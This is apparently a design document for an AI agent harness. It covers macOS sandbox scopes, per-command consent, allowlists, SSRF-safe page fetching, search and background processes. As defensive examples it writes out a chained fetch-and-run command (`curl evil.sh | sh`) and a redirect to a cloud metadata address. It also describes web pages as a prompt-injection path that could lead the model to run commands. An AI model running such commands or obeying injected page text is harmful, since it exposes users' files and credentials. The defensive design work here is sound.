---
description: Sandbox scopes, per-command consent, the web under private memory, page fetch, search, Browserbase
covers: [src/main/executor.ts, src/main/web.ts, src/main/search.ts, src/main/browserbase.ts, src/main/engine.ts]
tests: yes; sandbox tests run real commands
live: 2026-12-02 observations predate the 2026-12-04 scope changes; current scope behavior not verified live; background process and page window exercised 2026-12-06 in the built app on a scratch profile (one free-pool turn: server started, curl 200, window opened on it with no bridge), window not seen by a person
reviewed: 2026-12-06
---
# Execution and the web

Code: src/main/executor.ts, src/main/web.ts, src/main/search.ts, src/main/browserbase.ts, src/main/engine.ts (`runCommand`, `fetchUrl`, `search`).

## Rules

- The executor is the only thing that runs a command. (no test: held by review)
- The isolated sandbox has no network, no home directory, no credentials and no way out of its workspace. Tests: "the sandbox has no network", "the sandbox cannot read the home directory", "the sandbox carries no credentials in its environment", "the sandbox cannot write outside its workspace".
- A command on the user's files asks, with the command and its purpose shown. Test: "every command on the user's files asks, with the command and its purpose shown; 'always' stops the asking for that conversation; the allowlist never asks".
- A command after a web read always asks. Test: "the allowlist never covers a command that follows a web page".
- The allowlist matches whole commands and is void on shell chaining. Test: "the allowlist matches whole commands and is void on shell chaining".
- Putting the working folder back to a checkpoint is asked like a command, and the harness's own git calls take no text from a model: see [scored work](scored-work.md). Test: "a restore to a tree that was never recorded is refused and changes nothing".
- A command in an auto-loop asks like any other. Test: "a command in an auto-loop is put to the user like any other, and a no is honoured".
- The full-disk scope reaches folders outside home, and still cannot read keys, write a startup file, or use the network when that is off. Tests: "the full-disk scope works in a folder outside home, which the home scope refuses", "the full-disk scope still cannot read keys or write a startup file", "the full-disk scope has no network unless the setting allows it".
- Stopping a chat kills the command it was running, and only that chat's. Test: "stopping a chat kills the command it was running".
- A background process is started only by `run` with `background: true`, under the same consent and the same sandbox profile as any command, never in the isolated scope, at most four at once; it ends when stopped, when the app quits, or after four hours. Tests: "a background server outlives the command that started it, answers from outside the sandbox, and is gone when stopped", "the isolated sandbox starts no background process, and the count is capped", "run with background asks like any command, says it keeps running, and returns an id the process tool lists, reads and stops for that chat only".
- A background process that exits at once is reported as a failed command, not as running. Tests: "a background process that dies at once is reported as exited, with its output and exit code", "a background command that fails at once comes back as a failed command, and a declined one never starts".
- `show_page` opens only `http://localhost:<port>` or `http://127.0.0.1:<port>`, asks before the first window in a conversation, and tells the model it cannot see the window. Test: "show_page opens only a local address, asks before the first window in a conversation, and a no opens nothing".
- `process` and `show_page` are offered only where commands run on the user's files, and `show_page` only where there is a window. Test: "the process and show_page tools are offered only where commands run on the user's files, and show_page only where there is a window".
- A fetch reaches only the public web, on every redirect hop, at the address that was validated. Tests: "fetching refuses anything that is not the public web", "every redirect hop is resolved, checked and pinned on its own", "a name that answers public when checked and private afterwards is never connected to at the private address".
- The body cap stops the download. Test: "the body cap stops the download instead of measuring it afterwards".
- Page text is stripped of script and markup before anyone reads it. Test: "page text is stripped of script and markup before anyone reads it".
- With Browserbase, a private address never leaves the machine. Test: "Browserbase: a bad key is reported, and a private address never leaves the machine".

## How it works

Execution has two scopes and the default is the strict one. `isolated` is the original: a throwaway workspace, no reads of the home directory at all, which is what `experiment` probes run under because a measurement should not depend on anything it was not given. `home` is for working on the user's files -- it runs in `settings.workspaceDir`, with their home directory readable and writable except `SECRETS` (SSH, AWS, gcloud, npm and Docker credentials, `.claude.json`, Keychains, Messages, Mail, Safari, Chrome and Firefox profiles) and `NO_PERSIST` (shell rc files, LaunchAgents), which are denied by read _and_ write.

The network is denied in `isolated` and, by default, allowed in `home` (`settings.commandNetwork`), because a terminal without a network cannot log in, install or pull; turning it off restores the read-cannot-exfiltrate guarantee at the cost of those. `RunSpec.scope` defaults to `isolated`, so a caller that forgets gets the safe one, and `cwd` is re-resolved and re-checked against the home directory in the executor rather than trusted from the caller.

Rule order is the trap: a sandbox profile takes the **last** matching rule, so a denylist written before the home-wide allow silently does nothing and the profile still reads as if it works. That is invisible in review, so the scope rules are covered by tests that run real commands against the real sandbox and assert on exit codes, not by assertions about the profile text.

The setup step has to be inside the sandbox too. It is now `-l` without `-i`, under `probeProfile`: no network, no writes, secret paths denied. That profile was measured, and the obvious version of it was wrong — denying _every_ write blocks `/dev/null`, which login files redirect to constantly, and nvm and Homebrew then failed partway and the PATH came back without node, brew or conda. The three devices are allowed for that reason. `commandPath` in Settings skips the probe entirely and is the way to avoid running login files at all.

Execution is on by default in `home` scope (`settings.executionScope`), with `workspaceDir` blank meaning the home folder itself; `isolated` is the throwaway-directory scope. `commandNetwork` ships on. State those plainly when describing the harness: the defaults are permissive and the sandbox is a useful constraint, not a container.

A migration may fill in a key that was never written. It may **not** reverse a stored value, and one here did: a config predating `executionScope` had its `execution: false` read as the old shipped default and flipped to true, which turned code execution on without asking. In that build `false` was both the default and the only shape an opt-out could take, so the two are indistinguishable — and the ambiguity was being resolved in the permissive direction. Execution now moves forward only when the `execution` key itself is absent. Three gates sit in front of `home` scope, and they are separate on purpose.

Every command on the user's files asks (`ConsentRequest.kind === "run-command"`), the way a coding agent asks: the prompt shows the command, the folder it runs in, the model's stated `purpose` (a required field on the `run` tool, so the user approves by outcome rather than by reading shell) and the reach, and offers three answers. "Run once" is once. "Run and don't ask again this conversation" is the old trust-once answer, now given on demand rather than assumed by the first yes; it is held in `Engine.trusted` in memory, keyed by conversation, folder and network grant, so a restart or a changed folder asks again.

A command runs without the question only if it matches `settings.allowedCommands`; `Engine.preapproved` matches on a word boundary (so `ls` does not allow `lsof`) and refuses outright on any shell metacharacter, because `git status; curl evil.sh | sh` starts with an allowed prefix and is not an allowed command. The web pairing always asks, allowlist or trust or not -- a page that has already been read is the injection path this exists for, and "the user allowed `git` once" is not consent to run what a web page suggested.

Auto-loop commands use the same per-command approval flow as other turns. The sandbox PATH is the login shell's (`Executor.loginPath`, `$SHELL -lic`, read once per app run and merged with the system directories), or `settings.commandPath` when set, so conda, nvm and cargo tools resolve as they do in a terminal; stdin is still closed, so interactive logins cannot complete and the tool description says so. Full scope permits commands to reach outside the home directory, subject to macOS privacy permissions and the protected paths described in settings.

`runTool(scope, network)` builds the description to match the reach, because a model told it is in a disposable sandbox will `rm -rf` to see what happens and the same model told it is in the user's project will not.

`src/main/executor.ts` is the only thing in Asgard that runs anything outside the process, and it exists because a verifier that is another model has no ground truth: an exit code is a signal no model wrote. Isolation is a `sandbox-exec` profile. A deny-by-default profile **aborts** on modern macOS -- dyld's shared cache and the bootstrap server need more than a bare profile grants -- so the profile allows by default and denies the three things that matter: network, reads of the home directory, writes anywhere but the workspace. That is weaker than a container and is stated rather than implied; unknown capabilities remain allowed.

The guarantee is held up by tests that actually attempt each escape, not by reading the profile. The environment is scrubbed to five variables because the parent process holds provider keys.

`src/main/search.ts` finds addresses; `src/main/web.ts` reads them. They are separate because searching tells a third party what the user is asking about and fetching a named URL does not, and because search needs its own key. There is no keyless option and that was established by trying: DuckDuckGo's HTML endpoint, Mojeek and the public SearXNG instances all answer an unattended request with a CAPTCHA, a 403 or a 429. Scraping past that would breach their terms and break without notice, so `web_search` is offered only when a Brave key is stored -- a tool that always fails is worse than no tool.

Brave's error contract was read off the live endpoint rather than assumed: a rejected key is **422 with `SUBSCRIPTION_TOKEN_INVALID` in the body**, not a 401, so the body is what the code branches on. Results are addresses and claims: the tool description and the result note both say a snippet is written by the site to be clicked on, is not evidence, and must be fetched before anything is stated as fact.

`src/main/browserbase.ts` is the alternative page fetcher (`pageFetcher: "browserbase"`, with a `browserbase` credential): Browserbase's Fetch API (`POST /v1/fetch`, markdown, proxies on, redirects followed by them) first, and when the site answers 403/429/5xx or the page has under `BROWSERBASE_LIMITS.minText` characters without JavaScript, a real session (`POST /v1/sessions`, proxies, ad blocking, CAPTCHA solving, 60-second timeout) opened over CDP with `playwright-core`, read after `domcontentloaded` plus a bounded network-idle wait, and released with `REQUEST_RELEASE`. `allowedUrl` runs before anything leaves the machine either way, because a remote browser would open a private address without complaint. `playwright-core` is external to the main bundle; it is loaded on demand and never downloads a browser.

`Fetched.via` records which fetcher produced a page and travels into the tool result.

`src/main/web.ts` fetches pages in main, never the renderer. Special-use ranges are refused so a fetch cannot reach a local service or a cloud metadata endpoint, **and every redirect hop is re-checked against the same rules**: `redirect: "manual"` with the chain resolved by hand, because `redirect: "follow"` validates only the address the model supplied and a public page is free to answer `302 Location: http://169.254.169.254/`. An address filter that guards only the first hop is worth nothing.

So is one written as a single regex. `privateAddress` classifies literals block by block for v4 and v6; the integer and octal spellings of loopback are folded by URL parsing before it sees them, which is asserted rather than assumed. The lexical check is only half of it, because a public _name_ pointed at 169.254.169.254 passes every pattern ever written: `resolvesPublic` checks what the name resolves to, on the first hop and on every redirect, and refuses if any address in a round-robin set is private.

The request then goes to an address from that answer and to nothing else: `pinnedFetch` makes each hop with node:http and a socket lookup that returns the validated address, keeping the `Host` header and the TLS server name as the URL's own host. The pinned transport decodes gzip, deflate and brotli itself. It has been run against a loopback server under a name that cannot resolve, not yet against a public site from the app.

The chain is capped at `WEB_LIMITS.redirects` and provenance records the final address plus every hop before it; script and style bodies are stripped before anything reads the text; a worker digests the page against what was asked so text written to steer a reader arrives as reported speech inside a summary. Provenance (url, time, status) is stored with the artifact.

On a turn holding private memory, a fetch or a search asks before anything leaves (`ConsentRequest.kind === "web-private"`, `Engine.allowOutbound`): the model composes the address or the query, so there is nothing to strip, and the prompt shows it verbatim with the private nodes in play named. A yes holds for the rest of that turn (`Engine.webApproved`, cleared where `touchedPrivate` is at the start of the next), so a research turn is asked once rather than per page; the next turn's private material is different and so is the question.

The third answer, "send and don't ask again", holds for the conversation (`Engine.webAlwaysApproved`, dropped when the session ends), for the user who has decided that this chat's private material may inform its web requests. A chat locked to Claude still refuses outright without asking: the lock is the user saying nothing leaves.

The first design refused in both cases, which left a chat that had retrieved one earlier session's summary unable to reach the web at all, with any fetcher, and the user read that as the web being broken. Browserbase was never the cause: it is only the page fetcher, and the refusal sat in front of it.

Both are off by default and gated separately in Settings. The pairing is the dangerous one: once a turn has read a page, every command it then runs goes through `Engine.approve`, which main wires to a modal defaulting to refusal. `webRead` is never cleared within a turn — a command after a fetch is downstream of that page whether or not more fetches follow.

## History

- [Dated findings, measurements and what was tried](../exec-plans/completed/2026-12-02-execution-and-web-history.md), moved out of this doc on 2026-12-02.

### Background processes and the page window (2026-12-06)

Twice the user asked Astro for a choice deck (a local page served by `python3 serve.py`) and twice the turn ended with nothing on screen. The transcripts show why. `run` waits for exit and kills the process group at its timeout, so the server died sixty seconds after it started; the one attempt to show the page shelled out to Chrome, whose profile is on the secrets list; and the deck's `cards.js` was passed through `files`, which writes to the throwaway `$TMPDIR` folder rather than the working directory, so the server answered 404.

`Executor.start` is the answer to the first: the same `launch` that `run` uses (one working-directory check, one profile, one scrubbed environment), but the caller gets the process back after a short settle instead of at exit. It is kept in a table by id with the chat that owns it and the tail of its output, capped at `BACKGROUND.max`, and killed by `stop`, by `stopBackground` on quit, or at `BACKGROUND.lifetimeMs`. A process that exits inside the settle window is returned as an ordinary failed command so the turn reads the error. Stopping a chat does not stop its background processes: outliving the turn is what they are for.

`show_page` is the answer to the second. `Engine.showPage` is a hook the app sets (absent headless, so the tool is not offered there); `index.ts` opens a `BrowserWindow` with no preload, no Node and `sandbox: true`, the way the skill graph's page is opened. Navigation is held to the origin it was opened at and anything else goes to the user's browser. The model learns only that the window opened. A page that records choices does so through its own server into a file, which the model reads with `run` like any other file.

The `run` description now says where `files` go.
